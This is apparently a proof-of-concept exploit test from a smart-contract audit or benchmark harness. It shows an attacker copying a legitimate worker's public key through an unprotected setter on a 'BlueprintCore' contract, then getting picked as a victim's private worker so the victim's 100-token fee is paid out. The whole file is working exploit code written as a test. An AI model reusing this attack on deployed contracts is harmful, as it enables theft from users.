// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_467_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        address legitWorker = address(0xB0B);
        address attacker = address(0xA77AC);
        address victim = address(0x71C7);
        bytes memory legitKey = hex"0102030405060708";

        // Legitimate worker registers a public key.
        vm.prank(legitWorker);
        blueprint.setWorkerPublicKey(legitKey);

        // Attacker copies the legitimate key through the permissionless setter.
        vm.prank(attacker);
        bool ok = _bypass(
            "unprivilegedSetWorkerPublicKey",
            address(blueprint),
            abi.encodeCall(BlueprintCore.setWorkerPublicKey, (legitKey))
        );
        assertTrue(ok, "bypass failed");

        // Ensure the attacker address itself is registered with the copied key.
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(legitKey);

        assertEq(blueprint.getWorkerPublicKey(attacker), legitKey, "attacker key not copied");

        address[] memory workers = blueprint.getWorkerAddresses();
        bool found;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) {
                found = true;
                break;
            }
        }
        assertTrue(found, "attacker not in worker list");

        // Admin configures the payment token and create-agent cost.
        uint256 cost = 100e18;
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // Fund victim before registering the balance snapshot.
        mockToken.mint(victim, cost);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim approves the protocol for the normal create-agent fee.
        vm.prank(victim);
        mockToken.approve(address(blueprint), cost);

        bytes32 pid = keccak256("attacker-worker-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        // Victim selects the attacker as private worker and pays the fee.
        vm.prank(victim);
        bytes32 requestID =
            blueprint.createAgentWithToken(pid, proposal, attacker, serverURL, address(mockToken));

        (BlueprintCore.Status status, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint8(status), uint8(BlueprintCore.Status.Pickup), "request not pickup");
        assertEq(deployWorker, attacker, "attacker not assigned worker");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose funds");
        assertEq(
            mockToken.balanceOf(address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578)),
            cost,
            "fee not paid"
        );
    }
}

